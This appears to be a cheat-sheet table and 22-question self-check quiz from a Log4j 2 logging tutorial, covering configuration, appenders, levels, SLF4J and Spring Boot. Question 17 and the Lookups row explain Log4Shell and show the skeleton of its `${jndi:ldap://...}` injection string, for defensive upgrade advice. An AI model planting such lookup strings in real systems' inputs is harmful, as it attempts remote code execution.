| Dependencies | `log4j-api` + `log4j-core` (or `log4j-bom`) |
| Logger | `private static final Logger logger = LogManager.getLogger(App.class);` |
| Levels | TRACE < DEBUG < INFO < WARN < ERROR < FATAL; a level prints itself and more severe |
| No config | Default: console, ERROR only |
| Config file | `src/main/resources/log4j2.xml` (or `.properties/.yaml/.json`), or `-Dlog4j2.configurationFile` |
| Building blocks | Logger (what/level) → Appender (where) → Layout (how) |
| Appenders | Console, File (`append`), RollingFile (`filePattern`, size/time policies, `max`), Async |
| Pattern | `%d %-5level [%t] %c{1}:%L - %msg%n` |
| Hierarchy | Dotted names; level inherited from nearest ancestor |
| Additivity | Events also go to parent appenders; parent's level not re-checked; `additivity="false"` stops duplicates |
| Filters | `ThresholdFilter level="error"` for an error-only file |
| `{}` | No string building when level is off; args still evaluated → use lambdas / `isDebugEnabled()` |
| Exceptions | Exception as last arg → full stack trace |
| ThreadContext | `ThreadContext.put("user", u)` + `%X{user}`; clear it; SLF4J calls it MDC |
| Lookups | `${sys:}`, `${env:}`, `${date:}`… in config; message lookups removed (Log4Shell, CVE-2021-44228, fixed ≥ 2.17.1) |
| SLF4J bridge | `log4j-slf4j2-impl` (SLF4J → Log4j 2) |
| Spring Boot | Logback by default; `logging.level.*`, `logging.file.name`; to use Log4j 2 exclude `spring-boot-starter-logging` + add `spring-boot-starter-log4j2` |

---

## Check Yourself

1. Give four reasons to use a logging framework instead of `System.out.println`.
<details><summary>Answer</summary>Levels that can be switched without code changes; multiple destinations (files, console, DB); automatic timestamp/class/thread/line; rolling and compression of files; per-package levels; async/buffered performance.</details>

2. Which two jars do you need for Log4j 2, and what is each for?
<details><summary>Answer</summary><code>log4j-api</code> (Logger, LogManager — what your code uses) and <code>log4j-core</code> (the implementation: appenders, layouts, config).</details>

3. You call `logger.info("started")` and nothing prints, but `logger.error` does. Why?
<details><summary>Answer</summary>No configuration file was found, so Log4j uses the default configuration with level ERROR. Add <code>log4j2.xml</code> to <code>src/main/resources</code>.</details>

4. Your file is named `src/main/resources/log4j.xml`. Is it used?
<details><summary>Answer</summary>No. Log4j 2 looks for <code>log4j2*.xml/properties/yaml/json</code>. <code>log4j.xml</code> is the Log4j 1 name.</details>

5. Root level is `warn`. Which of TRACE, DEBUG, INFO, WARN, ERROR, FATAL are printed?
<details><summary>Answer</summary>WARN, ERROR, FATAL.</details>

6. Name the three building blocks of a Log4j configuration and the question each answers.
<details><summary>Answer</summary>Logger — what and at which level; Appender — where it goes; Layout — what a line looks like.</details>

7. What does `%-5level %c{1}:%L` print for an INFO message from line 30 of `com.telusko.app.App`?
<details><summary>Answer</summary><code>INFO  App:30</code> (level padded to 5 characters, last part of the logger name, line number).</details>

8. What's the difference between `fileName` and `filePattern` in a RollingFile appender?
<details><summary>Answer</summary><code>fileName</code> is the current active file; <code>filePattern</code> is the name template for rolled (old) files, with <code>%d{...}</code> for date and <code>%i</code> for counter. A <code>.gz</code>/<code>.zip</code> ending compresses them.</details>

9. A logger `com.telusko.dao` (level trace, additivity true, appender Console) and Root (level info, appenders Console and AppFile). What happens to a DEBUG message from `StudentDao`?
<details><summary>Answer</summary>It's printed twice on the console (dao's Console and Root's Console) and also written to app.log — the Root's level is not re-checked for events passed up by additivity.</details>

10. How do you stop the duplicates in question 9?
<details><summary>Answer</summary>Set <code>additivity="false"</code> on the <code>com.telusko.dao</code> logger (or don't attach the same appender twice).</details>

11. How do you make `error.log` contain only ERROR and FATAL?
<details><summary>Answer</summary>Add <code>&lt;ThresholdFilter level="error" onMatch="ACCEPT" onMismatch="DENY"/&gt;</code> to that appender (or <code>&lt;AppenderRef ref="ErrorFile" level="error"/&gt;</code>).</details>

12. Why is `logger.debug("x = " + x)` worse than `logger.debug("x = {}", x)`?
<details><summary>Answer</summary>Concatenation builds the string even when DEBUG is off. With <code>{}</code>, formatting only happens if the message is actually logged.</details>

13. With DEBUG off, does `logger.debug("report {}", buildReport())` call `buildReport()`? How to avoid it?
<details><summary>Answer</summary>Yes — Java evaluates arguments before the call (verified). Use a supplier <code>logger.debug("report {}", () -&gt; buildReport())</code> or wrap in <code>if (logger.isDebugEnabled())</code>.</details>

14. What happens with `logger.info("{} and {}", "a")`?
<details><summary>Answer</summary>It prints <code>a and {}</code> and the status logger warns "found 2 argument placeholders, but provided 1".</details>

15. How do you log an exception with its stack trace?
<details><summary>Answer</summary>Pass it as the last argument without a placeholder: <code>logger.error("failed for {}", id, e)</code>. <code>e.getMessage()</code> alone gives no stack trace.</details>

16. What is ThreadContext used for, and why must you clear it?
<details><summary>Answer</summary>It stores per-thread values (user, request id) that the pattern prints with <code>%X{key}</code>. Threads are reused in pools, so values left behind would appear in other requests' logs.</details>

17. What was Log4Shell, which versions were affected, and which version should you use?
<details><summary>Answer</summary>CVE-2021-44228 (Dec 2021): log4j-core 2.0-beta9 to 2.14.1 ran <code>${jndi:ldap://...}</code> lookups found in log messages, allowing remote code execution. Use at least 2.17.1 — in practice the latest (2.26.1).</details>

18. In 2.26.1, what does `logger.info("x " + "${java:version}")` print?
<details><summary>Answer</summary>The text literally: <code>x ${java:version}</code>. Message lookups no longer exist. Lookups only work in the configuration.</details>

19. What is SLF4J, and which jar sends SLF4J calls to Log4j 2?
<details><summary>Answer</summary>A logging facade (API only). <code>log4j-slf4j2-impl</code> routes SLF4J 2.x calls to Log4j 2.</details>

20. Which logging library does Spring Boot use by default, and how do you set `com.telusko` to DEBUG?
<details><summary>Answer</summary>SLF4J with Logback (from <code>spring-boot-starter-logging</code>). <code>logging.level.com.telusko=debug</code> in application.properties.</details>

21. You add `spring-boot-starter-log4j2` and the app crashes with `log4j-slf4j2-impl cannot be present with log4j-to-slf4j`. Why, and how to fix it?
<details><summary>Answer</summary>Both Logback (with the Log4j→SLF4J bridge) and Log4j 2 (with the SLF4J→Log4j bridge) are on the classpath, which would loop. Exclude <code>spring-boot-starter-logging</code> from the Spring Boot starters.</details>

22. What's the difference between an AsyncAppender and async loggers?
<details><summary>Answer</summary>AsyncAppender wraps other appenders with a queue and needs nothing extra. Async loggers (all-async via the context selector, or <code>&lt;AsyncLogger&gt;</code>) are faster and need the LMAX Disruptor jar. Both can lose queued messages on a crash.</details>
